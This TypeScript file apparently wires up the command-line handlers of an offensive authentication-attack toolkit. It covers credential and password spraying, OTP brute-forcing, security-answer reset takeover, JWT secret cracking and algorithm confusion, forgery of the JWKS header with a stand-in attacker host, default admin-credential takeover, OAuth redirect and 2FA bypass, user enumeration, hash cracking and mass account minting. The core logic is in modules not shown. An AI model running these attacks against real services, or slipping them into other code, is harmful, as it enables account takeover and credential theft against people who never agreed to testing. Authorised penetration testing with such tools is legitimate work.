import { command, type Ctx } from "../shared.js";

/** 认证 — 凭证与令牌 */
export const AuthnHandlers: Record<string, (ctx: Ctx) => Promise<number>> = {
  "cred-brute": command({ usage: "cred-brute <url> <outdir> --pairs-file F", desc: "credential spray (semantic classification)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const [url, dir] = positional as [string, string, ...string[]];
  const pairsFile = flags["pairs-file"];
  if (typeof pairsFile !== "string") { console.error("usage: velric-agent cred-brute <url> <outdir> --pairs-file F"); return 2; }
  const { probeCredBrute } = await import("../../domain/credBrute.js");
  const { readFile: rf } = await import("node:fs/promises");
  const pairs = JSON.parse(await rf(pairsFile, "utf8")) as { user: string; pass: string }[];
  const r = await probeCredBrute({ url, bodyTemplate: String(flags["body-template"] ?? "{}"), pairs, outputRoot: dir, cookie: typeof flags.cookie === "string" ? flags.cookie : undefined, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), delayMs: num(flags["delay-ms"]) });
  out({ tried: r.tried, valid: r.valid.length, semantics: r.semantics, throttled: r.throttled, hits: r.valid.slice(0, 10), artifacts: r.artifacts });
  return r.valid.length ? 0 : 1;
  } }),
  "otp-brute": command({ usage: "otp-brute <url> <outdir> --body-template T", desc: "OTP/2FA rate-limit & lockout measurement (+2FA secret leak detection)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const [url, dir] = positional as [string, string, ...string[]];
  
  const { probeOtpBrute } = await import("../../domain/otpBrute.js");
  const r = await probeOtpBrute({ url, bodyTemplate: String(flags["body-template"] ?? "{}"), samples: num(flags.samples), outputRoot: dir, cookie: typeof flags.cookie === "string" ? flags.cookie : undefined, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout) });
  out({ secretLeak: r.secretLeak, sent: r.sent, rateLimited: r.rateLimited, lockout: r.lockoutSigns.length, bruteForceable: r.bruteForceable, estimateSeconds: r.estimateSeconds, artifacts: r.artifacts });
  // hit = OTP endpoint is brute-forceable OR a 2FA secret leaked in plaintext.
  return r.bruteForceable || r.secretLeak.length > 0 ? 0 : 1;
  } }),
  "pass-policy": command({ usage: "pass-policy <url> <outdir> --body-template T", desc: "password policy surface (10-tier weak acceptance)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const [url, dir] = positional as [string, string, ...string[]];
  
  const { probePassPolicy } = await import("../../domain/passPolicy.js");
  const r = await probePassPolicy({ url, bodyTemplate: String(flags["body-template"] ?? "{}"), outputRoot: dir, cookie: typeof flags.cookie === "string" ? flags.cookie : undefined, bearer: typeof flags.bearer === "string" ? flags.bearer : undefined, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout) });
  out({ probed: r.probed, weakAccepted: r.weakAccepted.length, detail: r.weakAccepted.slice(0, 10), artifacts: r.artifacts });
  return r.weakAccepted.length ? 0 : 1;
  } }),
  "reset-abuse": command({ usage: "reset-abuse <resetUrl> <loginUrl> <outdir>", desc: "static security-answer takeover (spray → reset → login proof)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const [resetUrl, loginUrl, dir] = positional as [string, string, string, ...string[]];
  const answersFile = flags["answers-file"];
  if (typeof answersFile !== "string") { console.error("usage: velric-agent reset-abuse <resetUrl> <loginUrl> <outdir>"); return 2; }
  const { probeResetAbuse } = await import("../../domain/resetAbuse.js");
  const { readFile: rf } = await import("node:fs/promises");
  const answers = (await rf(answersFile, "utf8")).split("\n").map(x => x.trim()).filter(Boolean);
  const r = await probeResetAbuse({ resetUrl, loginUrl, email: String(flags.email ?? ""), answers, newPass: String(flags["new-pass"] ?? "VelricProbe99!"), resetTemplate: String(flags["reset-template"] ?? '{"email":"{EMAIL}","answer":"{ANSWER}","new":"{NEWPASS}","repeat":"{NEWPASS}"}'), loginTemplate: String(flags["login-template"] ?? '{"email":"{EMAIL}","password":"{PASS}"}'), outputRoot: dir, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout) });
  out({ tried: r.tried, acceptedAnswers: r.acceptedAnswers, takeover: r.takeover, hashEcho: r.hashEcho, evidence: r.evidence, artifacts: r.artifacts });
  // hit = any dictionary answer accepted (takeover implies it); a reset that never accepts is a miss.
  return r.takeover || r.acceptedAnswers.length > 0 ? 0 : 1;
  } }),
  "jwt-inspect": command({ usage: "jwt-inspect <outdir>", desc: "JWT decode + weak-secret crack (--wordlist a,b for a custom dictionary)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const dir = positional[0];
  if (!dir) { console.error("usage: velric-agent jwt-inspect <outdir>"); return 2; }
  const { inspectJwt } = await import("../../domain/jwt.js");
  const r = await inspectJwt({
    outputRoot: dir,
    secretsFile: typeof flags.secrets === "string" ? flags.secrets : undefined,
    jsDir: typeof flags.js === "string" ? flags.js : undefined,
    token: typeof flags.token === "string" ? flags.token : undefined,
    wordlist: jarr(flags, "wordlist"),
  });
  out(r);
  // decode alone is not a finding: 0 only when a token carries alg=none or a cracked weak secret.
  return r.analyses.some((a) => a.weakSecret !== null || a.algNone) ? 0 : 1;
  } }),
  "jwt-attack": command({ usage: "jwt-attack <token> <endpoint> <outdir>", desc: "JWT attack suite (alg confusion/weak key/kid, --public-key-file)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const [token, endpoint, dir] = positional as [string, string, string, ...string[]];
  
  const { probeJwtAttack } = await import("../../domain/jwtAttack.js");
  const cand = jarr(flags, "candidates");
  const r = await probeJwtAttack({
    token, endpoint, outputRoot: dir,
    headers: await jobj<Record<string, string>>(flags, "headers"),
    proxy: await resolveProxy(flags),
    timeoutMs: num(flags.timeout),
    secretCandidates: cand,
    publicKeyPem: typeof flags["public-key-file"] === "string" ? await import("node:fs/promises").then(fs => fs.readFile(flags["public-key-file"] as string, "utf8")) : undefined,
  });
  out(r);
  return r.attacks.some(a => a.verdict === "vulnerable") ? 0 : 1;
  } }),
  "jwks-forge": command({ usage: "jwks-forge <token> <oracleUrl> <outdir> --jwks-url U", desc: "JWT jku/x5u header forgery (attacker JWKS + claim elevation)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const [token, oracleUrl, dir] = positional as [string, string, string, ...string[]];
  
  const { probeJwksForge } = await import("../../domain/jwtJwksForge.js");
  let elevate: Record<string, unknown> | undefined;
  if (typeof flags["elevate-json"] === "string") { try { elevate = JSON.parse(flags["elevate-json"]) as Record<string, unknown>; } catch { console.error("bad --elevate-json"); return 2; } }
  const r = await probeJwksForge({ token, oracleUrl, jwksUrl: String(flags["jwks-url"] ?? "https://attacker-velric.example"), outputRoot: dir, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), elevate, kid: typeof flags.kid === "string" ? flags.kid : undefined });
  out({ supported: r.supported, forged: r.forged, evidence: r.evidence, artifacts: r.artifacts });
  return r.forged ? 0 : 1;
  } }),
  "login-replay": command({ usage: "login-replay <url> <u> <p> <outdir>", desc: "login + cookie export", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, jarrObj, resolveProxy } = ctx;
  const [b, user, passArg, dir] = positional as [string, string, string, string, ...string[]];
  // --pass-file reads the password from a file (0600) instead of argv,
  // where local users can see it in /proc.
  let pass = passArg;
  if (typeof flags["pass-file"] === "string") {
    const { readFile: rf } = await import("node:fs/promises");
    pass = (await rf(flags["pass-file"], "utf8")).trim();
  }
  if (!pass) { console.error("usage: velric-agent login-replay <url> <u> <p> <outdir>"); return 2; }
  const { replayLogin } = await import("../../domain/loginReplay.js");
  out(await replayLogin({ baseUrl: b, username: user, password: pass, outputRoot: dir, chromiumPath: typeof flags.chromium === "string" ? flags.chromium : undefined, proxy: await resolveProxy(flags) }));
  return 0;
  } }),

  "admin-creds": command({ usage: "admin-creds <baseUrl> <outdir> [--panels ids]", desc: "vendor default-credential takeover on admin panels (10 panels, marker-verified)", run: async (ctx) => {    const { positional, flags, out, num, jobj, jarr, resolveProxy } = ctx;
  const [url, dir] = positional as [string, string, ...string[]];
  
  const { probeAdminCreds } = await import("../../domain/adminCreds.js");
  const r = await probeAdminCreds({ baseUrl: url, outputRoot: dir, cookie: typeof flags.cookie === "string" ? flags.cookie : undefined, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), panels: jarr(flags, "panels") });
  out({ detected: r.detected, hits: r.hits, tried: r.tried, artifacts: r.artifacts });
  return r.hits.length ? 0 : 1;
  } }),
  "oauth-bypass": command({ usage: "oauth-bypass <authzUrl-{REDIRECT}> <legitRedirect> <outdir>", desc: "OAuth redirect_uri matrix + PKCE downgrade (takeover)", run: async (ctx) => {    const { positional, flags, out, num, jobj, resolveProxy } = ctx;
  const [authz, redirect, dir] = positional as [string, string, string, ...string[]];
  
  const { probeOAuthBypass } = await import("../../domain/oauthBypass.js");
  const r = await probeOAuthBypass({ authzUrl: authz, redirect, outputRoot: dir, cookie: typeof flags.cookie === "string" ? flags.cookie : undefined, headers: await jobj<Record<string, string>>(flags, "headers"), proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), pkce: flags.pkce !== false });
  out({ honest: r.honest, takeoverRisk: r.takeoverRisk, accepted: r.vectors.filter((v) => v.verdict === "accepted"), aux: r.aux, artifacts: r.artifacts });
  return r.takeoverRisk ? 0 : 1;
  } }),

  "2fa-bypass": command({ usage: "2fa-bypass <loginUrl> <verifyUrl> <protectedUrl> <outdir> --body-template T --user U --pass P", desc: "2FA step skip / OTP replay", run: async (ctx) => {    const { positional, flags, out, num, jobj, resolveProxy } = ctx;
  const [login, verify, protectedUrl, dir] = positional as [string, string, string, string, ...string[]];
  
  const { probeTwoFaBypass } = await import("../../domain/twoFaBypass.js");
  const r = await probeTwoFaBypass({ loginUrl: login, verifyUrl: verify, protectedUrl, bodyTemplate: String(flags["body-template"] ?? "{}"), verifyTemplate: typeof flags["verify-template"] === "string" ? flags["verify-template"] : undefined, tokenField: typeof flags["token-field"] === "string" ? flags["token-field"] : undefined, user: String(flags.user ?? ""), pass: String(flags.pass ?? ""), code: typeof flags.code === "string" ? flags.code : undefined, outputRoot: dir, proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), headers: await jobj<Record<string, string>>(flags, "headers") });
  out({ otpStepDetected: r.otpStepDetected, exploitable: r.exploitable, probes: r.probes, artifacts: r.artifacts });
  return r.exploitable ? 0 : 1;
  } }),
  "reset-deep": command({ usage: "reset-deep <requestUrl> <outdir> --body-template T --email E [--token T]", desc: "reset token shape/reuse/host-poison/alias depth", run: async (ctx) => {    const { positional, flags, out, num, jobj, resolveProxy } = ctx;
  const [requestUrl, dir] = positional as [string, string, ...string[]];
  if (typeof flags.email !== "string") { console.error("usage: velric-agent reset-deep <requestUrl> <outdir> --body-template T --email E [--token T]"); return 2; }
  const { probeResetDeep } = await import("../../domain/resetDeep.js");
  const r = await probeResetDeep({ requestUrl, bodyTemplate: String(flags["body-template"] ?? "{}"), email: flags.email, outputRoot: dir, token: typeof flags.token === "string" ? flags.token : undefined, submitUrl: typeof flags["submit-url"] === "string" ? flags["submit-url"] : undefined, loginUrl: typeof flags["login-url"] === "string" ? flags["login-url"] : undefined, proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), headers: await jobj<Record<string, string>>(flags, "headers") });
  out({ baseline: r.baseline, tokenShape: r.tokenShape, refererHosts: r.refererHosts, probes: r.probes, artifacts: r.artifacts });
  return r.probes.some((p) => p.verdict === "reusable" || p.verdict === "predictable" || p.verdict === "poison-suspect") ? 0 : 1;
  } }),

  "user-enum": command({ usage: "user-enum <url> <outdir> --mode login|register|reset --body-template T --known-user U --candidates a,b", desc: "account enumeration oracle (dual baseline)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, resolveProxy } = ctx;
  const [url, dir] = positional as [string, string, ...string[]];
  if (typeof flags["known-user"] !== "string") { console.error("usage: velric-agent user-enum <url> <outdir> --mode login|register|reset --body-template T --known-user U --candidates a,b"); return 2; }
  const { probeUserEnum } = await import("../../domain/userEnum.js");
  const r = await probeUserEnum({ url, bodyTemplate: String(flags["body-template"] ?? "{}"), mode: (typeof flags.mode === "string" ? flags.mode : "login") as never, knownUser: flags["known-user"], candidates: jarr(flags, "candidates") ?? [], password: typeof flags.password === "string" ? flags.password : undefined, outputRoot: dir, proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), headers: await jobj<Record<string, string>>(flags, "headers") });
  out({ mode: r.mode, oracle: r.oracle, existing: r.existing, rows: r.rows, artifacts: r.artifacts });
  return r.existing.length ? 0 : 1;
  } }),
  "spray": command({ usage: "spray <url> <outdir> --body-template T --users a,b --passwords p1,p2", desc: "lockout-aware password spray (per-user budget)", run: async (ctx) => {    const { positional, flags, out, num, jarr, jobj, resolveProxy } = ctx;
  const [url, dir] = positional as [string, string, ...string[]];
  
  const { sprayPasswords } = await import("../../domain/spray.js");
  const r = await sprayPasswords({ url, bodyTemplate: String(flags["body-template"] ?? "{}"), users: jarr(flags, "users") ?? [], passwords: jarr(flags, "passwords") ?? [], maxPerUser: num(flags["max-per-user"]), delayMs: num(flags.delay), outputRoot: dir, proxy: await resolveProxy(flags), timeoutMs: num(flags.timeout), headers: await jobj<Record<string, string>>(flags, "headers") });
  out({ tried: r.tried, hits: r.hits, lockedUsers: r.lockedUsers, throttled: r.throttled, artifacts: r.artifacts });
  return r.hits.some((h) => h.classification === "ok") ? 0 : 1;
  } }),
  "hash-crack": command({ usage: "hash-crack <hash[,hash]|file> <outdir> [--wordlist-file F]", desc: "identify + dictionary/rule crack (md5/sha/scrypt/pbkdf2)", run: async (ctx) => {    const { positional, flags, out, num } = ctx;
  const [hashesArg, dir] = positional as [string, string, ...string[]];
  
  const { readFile } = await import("node:fs/promises");
  const hashes = hashesArg.includes(",") ? hashesArg.split(",").map((h) => h.trim()) : /\.[a-z]+$/i.test(hashesArg) ? (await readFile(hashesArg, "utf8").catch(() => hashesArg)).split(/\r?\n/).map((h) => h.trim()).filter(Boolean) : [hashesArg];
  const wordlist = typeof flags["wordlist-file"] === "string" ? (await readFile(flags["wordlist-file"], "utf8")).split(/\r?\n/).map((w) => w.trim()).filter(Boolean) : undefined;
  const { crackHashes } = await import("../../domain/hashCrack.js");
  const r = await crackHashes({ hashes, outputRoot: dir, wordlist, rules: flags["no-rules"] !== true, maxSeconds: num(flags["max-seconds"]) });
  out({ cracked: r.cracked, unsupported: r.unsupported, attempts: r.attempts, elapsedMs: r.elapsedMs, artifacts: r.artifacts });
  return r.cracked.length ? 0 : 1;
  } }),

  "device-login": command({ usage: "device-login <loginUrl> <outdir> [--body-template T] [--extra-body[-file] J] [--sign-scheme[-file] J] [--cipher-key K]", desc: "anonymous device-registration login probe (unlimited account minting) — signed logins supported", run: async (ctx) => {    const { positional, flags, out, jobj, resolveProxy } = ctx;
  const [url, dir] = positional as [string, string, ...string[]];
  
  const { probeDeviceLogin } = await import("../../domain/deviceLogin.js");
  const r = await probeDeviceLogin({
    url, outputRoot: dir,
    bodyTemplate: typeof flags["body-template"] === "string" ? flags["body-template"] : undefined,
    extraBody: await jobj<Record<string, unknown>>(flags, "extra-body"),
    signScheme: await jobj<import("../../core/signing.js").SigningScheme>(flags, "sign-scheme"),
    cipherKey: typeof flags["cipher-key"] === "string" ? flags["cipher-key"] : undefined,
    proxy: await resolveProxy(flags),
  });
  out({ working: r.working, unlimited: r.unlimited, minted: r.minted, artifacts: r.artifacts });
  return r.working.length ? 0 : 1;
  } }),
};
